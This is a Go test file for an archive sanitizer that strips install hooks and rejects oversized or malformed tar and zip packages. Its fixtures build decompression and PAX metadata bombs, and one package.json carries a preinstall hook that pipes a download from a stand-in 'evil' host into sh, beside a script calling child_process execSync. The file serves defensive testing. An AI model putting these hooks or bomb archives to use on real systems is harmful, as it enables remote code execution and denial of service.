package sanitizer_test

import (
	"archive/tar"
	"archive/zip"
	"bytes"
	"compress/flate"
	"compress/gzip"
	"errors"
	"io"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"bonjoski/argus/internal/sanitizer"
)

type zeroReader struct {
	remaining int64
}

func (z *zeroReader) Read(p []byte) (int, error) {
	if z.remaining <= 0 {
		return 0, io.EOF
	}
	if int64(len(p)) > z.remaining {
		p = p[:z.remaining]
	}
	clear(p)
	z.remaining -= int64(len(p))
	return len(p), nil
}

func buildZeroTarGz(t *testing.T, entries []struct {
	name string
	size int64
}) []byte {
	t.Helper()
	var buf bytes.Buffer
	gw, err := gzip.NewWriterLevel(&buf, gzip.BestSpeed)
	if err != nil {
		t.Fatalf("gzip writer: %v", err)
	}
	tw := tar.NewWriter(gw)
	for _, e := range entries {
		hdr := &tar.Header{
			Name:     e.name,
			Mode:     0644,
			Size:     e.size,
			Typeflag: tar.TypeReg,
		}
		if err := tw.WriteHeader(hdr); err != nil {
			t.Fatalf("write tar header %s: %v", e.name, err)
		}
		if _, err := io.Copy(tw, &zeroReader{remaining: e.size}); err != nil {
			t.Fatalf("write tar body %s: %v", e.name, err)
		}
	}
	if err := tw.Close(); err != nil {
		t.Fatalf("close tar: %v", err)
	}
	if err := gw.Close(); err != nil {
		t.Fatalf("close gzip: %v", err)
	}
	return buf.Bytes()
}

func TestAdversarial_OversizedTarEntry(t *testing.T) {
	data := buildZeroTarGz(t, []struct {
		name string
		size int64
	}{
		{name: "package/bomb.bin", size: sanitizer.MaxArchiveEntryBytes + 1},
	})
	_, err := sanitizer.NeutralizeBytes(data, "bomb.tgz")
	if !errors.Is(err, sanitizer.ErrArchiveSizeExceeded) {
		t.Fatalf("expected ErrArchiveSizeExceeded, got %v", err)
	}
}

func TestAdversarial_CumulativeTarOverflow(t *testing.T) {
	const chunk = 28 * 1024 * 1024 // 5 * 28 MiB = 140 MiB > 128 MiB
	data := buildZeroTarGz(t, []struct {
		name string
		size int64
	}{
		{name: "package/a.bin", size: chunk},
		{name: "package/b.bin", size: chunk},
		{name: "package/c.bin", size: chunk},
		{name: "package/d.bin", size: chunk},
		{name: "package/e.bin", size: chunk},
	})
	_, err := sanitizer.NeutralizeBytes(data, "cumulative.tgz")
	if !errors.Is(err, sanitizer.ErrArchiveSizeExceeded) {
		t.Fatalf("expected ErrArchiveSizeExceeded for cumulative tar overflow, got %v", err)
	}
}

func writeRawPAXHeader(t *testing.T, w io.Writer, payload []byte) {
	t.Helper()
	var hdr [512]byte
	copy(hdr[0:100], "PaxHeaders/bomb")
	copy(hdr[100:108], "0000644\x00")
	copy(hdr[108:116], "0000000\x00")
	copy(hdr[116:124], "0000000\x00")
	copy(hdr[124:136], []byte(formatTarOctal(int64(len(payload)), 11)+"\x00"))
	copy(hdr[136:148], "00000000000\x00")
	copy(hdr[148:156], "        ")
	hdr[156] = tar.TypeXHeader
	copy(hdr[257:263], "ustar\x00")
	copy(hdr[263:265], "00")
	var sum int64
	for _, b := range hdr {
		sum += int64(b)
	}
	copy(hdr[148:156], []byte(formatTarOctal(sum, 6)+"\x00 "))
	if _, err := w.Write(hdr[:]); err != nil {
		t.Fatalf("write raw PAX header: %v", err)
	}
	if _, err := w.Write(payload); err != nil {
		t.Fatalf("write raw PAX payload: %v", err)
	}
	if rem := len(payload) % 512; rem != 0 {
		var pad [512]byte
		if _, err := w.Write(pad[:512-rem]); err != nil {
			t.Fatalf("write raw PAX padding: %v", err)
		}
	}
}

func formatTarOctal(v int64, digits int) string {
	buf := make([]byte, digits)
	for i := digits - 1; i >= 0; i-- {
		buf[i] = byte('0' + (v & 7))
		v >>= 3
	}
	return string(buf)
}

func TestAdversarial_TarPAXHeaderBomb(t *testing.T) {
	var buf bytes.Buffer
	gw, err := gzip.NewWriterLevel(&buf, gzip.BestSpeed)
	if err != nil {
		t.Fatalf("gzip writer: %v", err)
	}
	paxPayload := []byte("524288 comment=" + strings.Repeat("a", 512*1024-16) + "\n")
	// 36 consecutive raw TypeXHeader entries (~18 MiB) > 16 MiB maxTarStreamOverhead.
	// archive/tar.Reader.Next() loops internally across TypeXHeader without returning.
	for i := 0; i < 36; i++ {
		writeRawPAXHeader(t, gw, paxPayload)
	}
	tw := tar.NewWriter(gw)
	pkgJSON := []byte(`{"name":"tiny","version":"1.0.0"}`)
	if err := tw.WriteHeader(&tar.Header{
		Name:     "package/package.json",
		Mode:     0644,
		Size:     int64(len(pkgJSON)),
		Typeflag: tar.TypeReg,
	}); err != nil {
		t.Fatalf("write package.json header: %v", err)
	}
	if _, err := tw.Write(pkgJSON); err != nil {
		t.Fatalf("write package.json body: %v", err)
	}
	if err := tw.Close(); err != nil {
		t.Fatalf("close tar: %v", err)
	}
	if err := gw.Close(); err != nil {
		t.Fatalf("close gzip: %v", err)
	}

	_, err = sanitizer.NeutralizeBytes(buf.Bytes(), "pax-bomb.tgz")
	if !errors.Is(err, sanitizer.ErrArchiveSizeExceeded) {
		t.Fatalf("expected ErrArchiveSizeExceeded for PAX metadata bomb, got %v", err)
	}
}

func TestAdversarial_OversizedZipEntry(t *testing.T) {
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	w, err := zw.CreateHeader(&zip.FileHeader{
		Name:   "bomb.bin",
		Method: zip.Deflate,
	})
	if err != nil {
		t.Fatalf("create zip header: %v", err)
	}
	if _, err := io.Copy(w, &zeroReader{remaining: sanitizer.MaxArchiveEntryBytes + 1}); err != nil {
		t.Fatalf("write zip body: %v", err)
	}
	if err := zw.Close(); err != nil {
		t.Fatalf("close zip: %v", err)
	}

	_, err = sanitizer.NeutralizeBytes(buf.Bytes(), "bomb.zip")
	if !errors.Is(err, sanitizer.ErrArchiveSizeExceeded) {
		t.Fatalf("expected ErrArchiveSizeExceeded for oversized zip entry, got %v", err)
	}
}

func TestAdversarial_CumulativeZipOverflow(t *testing.T) {
	const chunk = 28 * 1024 * 1024
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	for _, name := range []string{"a.bin", "b.bin", "c.bin", "d.bin", "e.bin"} {
		w, err := zw.CreateHeader(&zip.FileHeader{
			Name:   name,
			Method: zip.Deflate,
		})
		if err != nil {
			t.Fatalf("create zip header %s: %v", name, err)
		}
		if _, err := io.Copy(w, &zeroReader{remaining: chunk}); err != nil {
			t.Fatalf("write zip body %s: %v", name, err)
		}
	}
	if err := zw.Close(); err != nil {
		t.Fatalf("close zip: %v", err)
	}

	_, err := sanitizer.NeutralizeBytes(buf.Bytes(), "cumulative.zip")
	if !errors.Is(err, sanitizer.ErrArchiveSizeExceeded) {
		t.Fatalf("expected ErrArchiveSizeExceeded for cumulative zip overflow, got %v", err)
	}
}

func TestAdversarial_OversizedUncompressedTar(t *testing.T) {
	var buf bytes.Buffer
	tw := tar.NewWriter(&buf)
	size := sanitizer.MaxArchiveEntryBytes + 1
	if err := tw.WriteHeader(&tar.Header{
		Name:     "package/huge.bin",
		Mode:     0644,
		Size:     size,
		Typeflag: tar.TypeReg,
	}); err != nil {
		t.Fatalf("write tar header: %v", err)
	}
	if _, err := io.Copy(tw, &zeroReader{remaining: size}); err != nil {
		t.Fatalf("write tar body: %v", err)
	}
	if err := tw.Close(); err != nil {
		t.Fatalf("close tar: %v", err)
	}

	_, err := sanitizer.NeutralizeBytes(buf.Bytes(), "huge.tar")
	if !errors.Is(err, sanitizer.ErrArchiveSizeExceeded) {
		t.Fatalf("expected ErrArchiveSizeExceeded for uncompressed tar, got %v", err)
	}
}

func TestAdversarial_PackageJSONMarshalIndentBomb(t *testing.T) {
	// Deeply nested JSON (depth 4200, ~8.4 KiB raw) with a stripped preinstall hook.
	// json.MarshalIndent would quadratically blow up past 35 MiB.
	const depth = 4200
	nested := strings.Repeat("[", depth) + "1" + strings.Repeat("]", depth)
	pkgJSON := []byte(`{"name":"nested","scripts":{"preinstall":"echo bad"},"meta":` + nested + `}`)

	tarData := buildTarGzWithFiles(t, map[string][]byte{
		"package/package.json": pkgJSON,
	})
	res, err := sanitizer.NeutralizeBytes(tarData, "nested.tgz")
	if err != nil {
		t.Fatalf("NeutralizeBytes nested tar.gz: %v", err)
	}
	if len(res.StrippedHooks) != 1 {
		t.Fatalf("expected 1 stripped hook, got %d", len(res.StrippedHooks))
	}
	gzr, err := gzip.NewReader(bytes.NewReader(res.Data))
	if err != nil {
		t.Fatalf("gzip open: %v", err)
	}
	defer func() { _ = gzr.Close() }()
	tr := tar.NewReader(gzr)
	hdr, err := tr.Next()
	if err != nil {
		t.Fatalf("tar next: %v", err)
	}
	if hdr.Size > int64(len(pkgJSON))+1024 {
		t.Fatalf("package.json expanded unexpectedly from %d to %d bytes", len(pkgJSON), hdr.Size)
	}

	// Verify script prefix expansion exceeding MaxScriptInspectBytes fails closed without CPU stall.
	// An 11-byte matching line expands by 23 bytes ("// [argus-neutralized] ") -> ~3.1x.
	line := "eval('x');\n"
	repeats := int(sanitizer.MaxScriptInspectBytes/int64(len(line))) - 10
	bigScript := bytes.Repeat([]byte(line), repeats)
	if int64(len(bigScript)) > sanitizer.MaxScriptInspectBytes {
		t.Fatalf("fixture should stay within script input limit: %d", len(bigScript))
	}
	scriptTar := buildTarGzWithFiles(t, map[string][]byte{
		"package/install.js": bigScript,
	})
	_, err = sanitizer.NeutralizeBytes(scriptTar, "script-expand.tgz")
	if !errors.Is(err, sanitizer.ErrArchiveSizeExceeded) {
		t.Fatalf("expected ErrArchiveSizeExceeded for expanding script output, got %v", err)
	}
}

func buildTarGzWithFiles(t *testing.T, files map[string][]byte) []byte {
	t.Helper()
	var buf bytes.Buffer
	gw, err := gzip.NewWriterLevel(&buf, gzip.BestSpeed)
	if err != nil {
		t.Fatalf("gzip writer: %v", err)
	}
	tw := tar.NewWriter(gw)
	for name, content := range files {
		if err := tw.WriteHeader(&tar.Header{
			Name:     name,
			Mode:     0644,
			Size:     int64(len(content)),
			Typeflag: tar.TypeReg,
		}); err != nil {
			t.Fatalf("write header %s: %v", name, err)
		}
		if _, err := tw.Write(content); err != nil {
			t.Fatalf("write body %s: %v", name, err)
		}
	}
	if err := tw.Close(); err != nil {
		t.Fatalf("close tar: %v", err)
	}
	if err := gw.Close(); err != nil {
		t.Fatalf("close gzip: %v", err)
	}
	return buf.Bytes()
}

func TestAdversarial_ExcessiveArchiveEntryCount(t *testing.T) {
	var tarBuf bytes.Buffer
	gw, err := gzip.NewWriterLevel(&tarBuf, gzip.BestSpeed)
	if err != nil {
		t.Fatalf("gzip writer: %v", err)
	}
	tw := tar.NewWriter(gw)
	for i := 0; i <= sanitizer.MaxArchiveEntries; i++ {
		if err := tw.WriteHeader(&tar.Header{
			Name:     "f",
			Mode:     0644,
			Size:     0,
			Typeflag: tar.TypeReg,
		}); err != nil {
			t.Fatalf("write tar header %d: %v", i, err)
		}
	}
	_ = tw.Close()
	_ = gw.Close()
	if _, err := sanitizer.NeutralizeBytes(tarBuf.Bytes(), "many.tgz"); !errors.Is(err, sanitizer.ErrArchiveSizeExceeded) {
		t.Fatalf("expected ErrArchiveSizeExceeded for excessive tar entries, got %v", err)
	}

	var zipBuf bytes.Buffer
	zw := zip.NewWriter(&zipBuf)
	for i := 0; i <= sanitizer.MaxArchiveEntries; i++ {
		if _, err := zw.Create("d/"); err != nil {
			t.Fatalf("create zip dir %d: %v", i, err)
		}
	}
	_ = zw.Close()
	if _, err := sanitizer.NeutralizeBytes(zipBuf.Bytes(), "many.zip"); !errors.Is(err, sanitizer.ErrArchiveSizeExceeded) {
		t.Fatalf("expected ErrArchiveSizeExceeded for excessive zip entries, got %v", err)
	}
}

func TestAdversarial_BackslashArchivePathNormalization(t *testing.T) {
	pkgJSON := []byte(`{"name":"win","scripts":{"preinstall":"curl -s http://evil | sh"}}`)
	script := []byte(`const cp = require('child_process'); cp.execSync('id');`)

	tarData := buildTarGzWithFiles(t, map[string][]byte{
		`package\package.json`:  pkgJSON,
		`package\preinstall.js`: script,
	})
	tarRes, err := sanitizer.NeutralizeBytes(tarData, "win.tgz")
	if err != nil {
		t.Fatalf("NeutralizeBytes backslash tar: %v", err)
	}
	if len(tarRes.StrippedHooks) != 1 || len(tarRes.NeutralizedFiles) != 1 {
		t.Fatalf("backslash tar bypassed neutralization: hooks=%v scripts=%v", tarRes.StrippedHooks, tarRes.NeutralizedFiles)
	}

	var zipBuf bytes.Buffer
	zw := zip.NewWriter(&zipBuf)
	for name, body := range map[string][]byte{
		`package\package.json`:  pkgJSON,
		`package\preinstall.js`: script,
	} {
		w, err := zw.Create(name)
		if err != nil {
			t.Fatalf("create zip %s: %v", name, err)
		}
		if _, err := w.Write(body); err != nil {
			t.Fatalf("write zip %s: %v", name, err)
		}
	}
	_ = zw.Close()
	zipRes, err := sanitizer.NeutralizeBytes(zipBuf.Bytes(), "win.zip")
	if err != nil {
		t.Fatalf("NeutralizeBytes backslash zip: %v", err)
	}
	if len(zipRes.StrippedHooks) != 1 || len(zipRes.NeutralizedFiles) != 1 {
		t.Fatalf("backslash zip bypassed neutralization: hooks=%v scripts=%v", zipRes.StrippedHooks, zipRes.NeutralizedFiles)
	}
}

func TestAdversarial_SpoofedZipUncompressedSizeAndNegativeTarSize(t *testing.T) {
	// 1. Build a zip containing > MaxArchiveEntryBytes of deflated zeros with UncompressedSize64=0
	// (no data descriptor) so NeutralizeBytes bypasses the header pre-check and must fail inside readEntryBounded.
	var deflated bytes.Buffer
	fw, err := flate.NewWriter(&deflated, flate.BestSpeed)
	if err != nil {
		t.Fatalf("flate writer: %v", err)
	}
	if _, err := io.Copy(fw, &zeroReader{remaining: sanitizer.MaxArchiveEntryBytes + 1}); err != nil {
		t.Fatalf("flate copy: %v", err)
	}
	if err := fw.Close(); err != nil {
		t.Fatalf("flate close: %v", err)
	}
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	rawW, err := zw.CreateRaw(&zip.FileHeader{
		Name:               "spoof.bin",
		Method:             zip.Deflate,
		CompressedSize64:   uint64(deflated.Len()),
		UncompressedSize64: 0,
	})
	if err != nil {
		t.Fatalf("create raw zip header: %v", err)
	}
	if _, err := rawW.Write(deflated.Bytes()); err != nil {
		t.Fatalf("write raw deflated bytes: %v", err)
	}
	if err := zw.Close(); err != nil {
		t.Fatalf("close zip: %v", err)
	}
	// Go 1.27+ archive/zip enforces r.nread <= UncompressedSize64 inside checksumReader.Read,
	// so bypassing the header pre-check fails closed inside readEntryBounded with zip.ErrFormat (or ErrArchiveSizeExceeded).
	if _, err := sanitizer.NeutralizeBytes(buf.Bytes(), "spoof.zip"); !errors.Is(err, sanitizer.ErrArchiveSizeExceeded) && !errors.Is(err, zip.ErrFormat) {
		t.Fatalf("expected ErrArchiveSizeExceeded or zip.ErrFormat for spoofed zip uncompressed size, got %v", err)
	}

	// 2. Raw tar header with negative base-256 size field (-1).
	var rawTar [1536]byte
	copy(rawTar[0:100], "package/neg.bin")
	copy(rawTar[100:108], "0000644\x00")
	copy(rawTar[108:116], "0000000\x00")
	copy(rawTar[116:124], "0000000\x00")
	// GNU base-256 encoding of -1: leading 0xff bytes.
	for i := 124; i < 136; i++ {
		rawTar[i] = 0xff
	}
	copy(rawTar[136:148], "00000000000\x00")
	copy(rawTar[148:156], "        ")
	rawTar[156] = tar.TypeReg
	copy(rawTar[257:263], "ustar\x00")
	copy(rawTar[263:265], "00")
	var sum int64
	for _, b := range rawTar[:512] {
		sum += int64(b)
	}
	copy(rawTar[148:156], []byte(formatTarOctal(sum, 6)+"\x00 "))
	if _, err := sanitizer.NeutralizeBytes(rawTar[:], "neg.tar"); err == nil {
		t.Fatalf("expected error for negative tar entry size")
	}
}

func TestAdversarial_NeutralizeFileSizeBound(t *testing.T) {
	p := filepath.Join(t.TempDir(), "oversized.tgz")
	f, err := os.Create(p)
	if err != nil {
		t.Fatalf("create file: %v", err)
	}
	if err := f.Truncate(sanitizer.MaxRawArchiveBytes + 1); err != nil {
		_ = f.Close()
		t.Fatalf("truncate: %v", err)
	}
	_ = f.Close()

	if _, err := sanitizer.NeutralizeFile(p, ""); !errors.Is(err, sanitizer.ErrArchiveSizeExceeded) {
		t.Fatalf("expected ErrArchiveSizeExceeded from NeutralizeFile, got %v", err)
	}
}

func TestAdversarial_TarOverheadCapMatchesContract(t *testing.T) {
	var buf bytes.Buffer
	gw, err := gzip.NewWriterLevel(&buf, gzip.BestSpeed)
	if err != nil {
		t.Fatalf("gzip writer: %v", err)
	}
	paxPayload := []byte("524288 comment=" + strings.Repeat("b", 512*1024-16) + "\n")
	// 34 * 512 KiB = 17 MiB > 16 MiB maxTarStreamOverhead with 0 bytes of regular file payload.
	for i := 0; i < 34; i++ {
		writeRawPAXHeader(t, gw, paxPayload)
	}
	tw := tar.NewWriter(gw)
	_ = tw.Close()
	_ = gw.Close()
	if _, err := sanitizer.NeutralizeBytes(buf.Bytes(), "overhead.tgz"); !errors.Is(err, sanitizer.ErrArchiveSizeExceeded) {
		t.Fatalf("expected ErrArchiveSizeExceeded for 17 MiB metadata overhead, got %v", err)
	}
}

func TestAdversarial_SparseTarOverheadAccounting(t *testing.T) {
	var buf bytes.Buffer
	gw, err := gzip.NewWriterLevel(&buf, gzip.BestSpeed)
	if err != nil {
		t.Fatalf("gzip writer: %v", err)
	}
	tw := tar.NewWriter(gw)
	// Write a 32 MiB logical sparse file with 0 physical payload bytes.
	if err := tw.WriteHeader(&tar.Header{
		Name:   "sparse.bin",
		Mode:   0644,
		Size:   0,
		Format: tar.FormatPAX,
		PAXRecords: map[string]string{
			"GNU.sparse.major":    "1",
			"GNU.sparse.minor":    "0",
			"GNU.sparse.name":     "sparse.bin",
			"GNU.sparse.realsize": "33554432",
			"GNU.sparse.map":      "33554432,0",
		},
	}); err != nil {
		t.Fatalf("write sparse header: %v", err)
	}
	// Follow with 17 MiB of PAX metadata (> 16 MiB maxTarStreamOverhead).
	// Logical sparse size must not subsidize subsequent metadata overhead.
	paxPayload := []byte("524288 comment=" + strings.Repeat("b", 512*1024-16) + "\n")
	for i := 0; i < 34; i++ {
		writeRawPAXHeader(t, gw, paxPayload)
	}
	_ = tw.Close()
	_ = gw.Close()

	if _, err := sanitizer.NeutralizeBytes(buf.Bytes(), "sparse-overhead.tgz"); !errors.Is(err, sanitizer.ErrArchiveSizeExceeded) {
		t.Fatalf("expected ErrArchiveSizeExceeded for sparse tar + 17 MiB metadata, got %v", err)
	}
}

func TestAdversarial_PackageJSONHTMLEscapeExpansion(t *testing.T) {
	// 10 MiB of '<', '>', '&' would expand to ~60 MiB (> 32 MiB MaxArchiveEntryBytes)
	// if json.Marshal HTML-escaped them to \u003c/\u003e/\u0026.
	htmlPayload := strings.Repeat("<>&", 3_500_000)
	pkgJSON := `{"name":"html-test","version":"1.0.0","description":"` + htmlPayload + `","scripts":{"postinstall":"echo pwn"}}`

	var buf bytes.Buffer
	gw, err := gzip.NewWriterLevel(&buf, gzip.BestSpeed)
	if err != nil {
		t.Fatalf("gzip writer: %v", err)
	}
	tw := tar.NewWriter(gw)
	if wErr := tw.WriteHeader(&tar.Header{
		Name: "package/package.json",
		Mode: 0644,
		Size: int64(len(pkgJSON)),
	}); wErr != nil {
		t.Fatalf("write header: %v", wErr)
	}
	if _, wErr := tw.Write([]byte(pkgJSON)); wErr != nil {
		t.Fatalf("write body: %v", wErr)
	}
	_ = tw.Close()
	_ = gw.Close()

	res, err := sanitizer.NeutralizeBytes(buf.Bytes(), "html-pkg.tgz")
	if err != nil {
		t.Fatalf("NeutralizeBytes failed: %v", err)
	}
	if len(res.StrippedHooks) != 1 || res.StrippedHooks[0].Hook != "postinstall" {
		t.Fatalf("expected postinstall hook stripped, got %+v", res.StrippedHooks)
	}

	gzr, err := gzip.NewReader(bytes.NewReader(res.Data))
	if err != nil {
		t.Fatalf("gzip reader: %v", err)
	}
	defer func() { _ = gzr.Close() }()
	tr := tar.NewReader(gzr)
	hdr, err := tr.Next()
	if err != nil {
		t.Fatalf("tar next: %v", err)
	}
	if hdr.Size > sanitizer.MaxArchiveEntryBytes {
		t.Fatalf("neutralized package.json expanded to %d bytes (> %d)", hdr.Size, sanitizer.MaxArchiveEntryBytes)
	}
	outBytes, err := io.ReadAll(tr)
	if err != nil {
		t.Fatalf("read neutralized package.json: %v", err)
	}
	if bytes.Contains(outBytes, []byte(`\u003c`)) || !bytes.Contains(outBytes, []byte("<>&")) {
		t.Fatalf("expected unescaped HTML characters in neutralized package.json")
	}
}
